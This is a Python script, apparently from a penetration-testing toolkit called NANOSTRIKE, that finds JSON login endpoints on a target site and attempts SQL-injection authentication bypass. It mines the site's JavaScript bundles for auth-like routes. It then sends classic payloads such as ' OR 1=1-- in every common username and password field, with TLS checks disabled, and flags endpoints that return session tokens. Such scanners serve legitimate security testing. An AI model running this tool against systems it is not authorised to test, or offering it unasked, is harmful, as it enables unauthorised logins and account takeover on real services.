#!/usr/bin/env python3
"""Generic REST/JSON API injection probe (SQLi auth-bypass focus).

An API-first app authenticates through a JSON endpoint (POST {email,password})
rather than an HTML <form>, so form-based scanners never see it and never test
it. This probe reaches that surface generically:

  1. Mine the app's OWN JS bundles for endpoint path literals and the paths passed
     to HTTP `.post(...)` calls — no hardcoded routes.
  2. Keep the ones that look like authentication (generic keyword set:
     login/signin/authenticate/session/token/auth), plus any auth-ish API URL
     handed in from discovery.
  3. Differential test: send a baseline JSON body (random credentials) and then
     the same body with universal SQLi payloads in the identifier field(s). If a
     request that SHOULD fail instead returns a session (a token, or 2xx where the
     baseline got 401/403), the endpoint is injectable — authentication bypassed.

Field names are not hardcoded to a target: the probe shotguns a generic set of
credential field names (email/username/user/login/mail + password/pass/...) into
one body, so the API picks whichever keys it needs and ignores the rest. The
payloads are the same universal SQLi strings a human would try on any login.

Usage:
    api-inject-probe <seed-url> [<discovered-url> ...]

Auth/UA via the generic NANOSTRIKE_COOKIE / NANOSTRIKE_USER_AGENT env vars.
"""
import os, sys, re, json, urllib.request, urllib.parse, ssl, random, string

UA = os.environ.get("NANOSTRIKE_USER_AGENT",
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
COOKIE = os.environ.get("NANOSTRIKE_COOKIE", "")
MAX_ENDPOINTS = int(os.environ.get("NANOSTRIKE_API_ENDPOINTS", "25"))

_SSL = ssl.create_default_context()
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE

# Generic credential field names and universal SQLi payloads. Target-agnostic.
ID_FIELDS = ["email", "username", "user", "login", "mail", "userName", "name", "account"]
SECRET_FIELDS = ["password", "pass", "passwd", "pwd", "secret", "pin"]
SQLI = ["' OR 1=1--", "' OR '1'='1' -- ", "') OR ('1'='1'--", "' OR 1=1#",
        "admin'--", "\" OR \"1\"=\"1"]
# A path looks like authentication if it mentions one of these (generic).
AUTH_RE = re.compile(r"(login|sign[-_]?in|authenticate|/auth|session|token|logon)", re.I)
# Endpoint path literals and the paths handed to `.post(...)` in the bundles.
PATH_LIT_RE = re.compile(r"[\"'`](/(?:rest|api|auth|v\d+)/[A-Za-z0-9/_-]+)[\"'`]")
POST_PATH_RE = re.compile(r"\.post\([^,)]*?[\"'`]([^\"'`]*?/[A-Za-z0-9/_-]*(?:login|signin|authenticate|session|token|auth)[A-Za-z0-9/_-]*)[\"'`]", re.I)


def fetch(url):
    try:
        req = urllib.request.Request(url, headers={"User-Agent": UA})
        if COOKIE:
            req.add_header("Cookie", COOKIE)
        with urllib.request.urlopen(req, timeout=20, context=_SSL) as r:
            return r.read(8 * 1024 * 1024).decode("utf-8", "replace")
    except Exception:
        return ""


def rnd(n=10):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))


def post_json(url, body):
    """POST a JSON body. Returns (status, text). Status 0 on transport error."""
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, method="POST",
                                 headers={"User-Agent": UA,
                                          "Content-Type": "application/json",
                                          "Accept": "application/json"})
    if COOKIE:
        req.add_header("Cookie", COOKIE)
    try:
        with urllib.request.urlopen(req, timeout=20, context=_SSL) as r:
            return r.status, r.read(65536).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(65536).decode("utf-8", "replace")
        except Exception:
            return e.code, ""
    except Exception:
        return 0, ""


TOKEN_RE = re.compile(r'("?(token|authentication|access_token|jwt|bearer|sessionid)"?\s*[:=])'
                      r'|(\beyJ[A-Za-z0-9_-]{10,}\.)', re.I)


def granted(status, text):
    """Does this response look like a granted session?"""
    if status in (200, 201) and (TOKEN_RE.search(text) or len(text) > 60):
        return True
    return False


def body_with(id_value, secret_value):
    b = {}
    for f in ID_FIELDS:
        b[f] = id_value
    for f in SECRET_FIELDS:
        b[f] = secret_value
    return b


def discover_endpoints(seed, extra):
    base = "{0.scheme}://{0.netloc}".format(urllib.parse.urlparse(seed))
    # JS bundles referenced by the root page + any .js in the discovered list.
    root = fetch(base + "/")
    js_urls = [urllib.parse.urljoin(base + "/", s)
               for s in re.findall(r'<script[^>]+src="([^"]+)"', root, re.I)]
    js_urls += [u for u in extra if re.search(r"\.(m?js)(\?|$)", u, re.I)]
    js_urls = list(dict.fromkeys(js_urls))[:10]

    paths = set()
    for u in js_urls:
        body = fetch(u)
        if not body:
            continue
        for m in PATH_LIT_RE.findall(body):
            paths.add(m)
        for m in POST_PATH_RE.findall(body):
            if m.startswith("/"):
                paths.add(m)
    # Auth-ish paths from the discovered URL list too.
    for u in extra:
        p = urllib.parse.urlparse(u).path
        if p.startswith("/"):
            paths.add(p)
    auth = sorted(p for p in paths if AUTH_RE.search(p))
    return base, auth[:MAX_ENDPOINTS]


def main():
    if len(sys.argv) < 2:
        print("usage: api-inject-probe <seed-url> [<url> ...]", file=sys.stderr)
        return 2
    seed = sys.argv[1]
    if not re.match(r"^https?://", seed):
        seed = "http://" + seed
    extra = sys.argv[2:]

    base, auth_paths = discover_endpoints(seed, extra)
    print("[api-inject] auth-like endpoints discovered: %d %s"
          % (len(auth_paths), auth_paths), file=sys.stderr)
    if not auth_paths:
        print("[api-inject] no authentication endpoints discovered", file=sys.stderr)
        return 0

    proven = []
    for path in auth_paths:
        url = base + path
        # Baseline: random credentials must NOT be granted, or this endpoint is
        # not a credential check we can reason about — skip it (no false positive).
        bstatus, btext = post_json(url, body_with(rnd() + "@" + rnd() + ".com", rnd()))
        if granted(bstatus, btext):
            continue
        for payload in SQLI:
            istatus, itext = post_json(url, body_with(payload, rnd()))
            if granted(istatus, itext):
                tok = "token" if TOKEN_RE.search(itext) else "2xx session"
                print("[PROVEN] SQLi auth-bypass: POST %s | payload %r granted a %s "
                      "(baseline %s -> injected %s)"
                      % (path, payload, tok, bstatus, istatus))
                proven.append(path)
                break

    print("[api-inject] %d endpoint(s) tested, %d injectable"
          % (len(auth_paths), len(proven)), file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
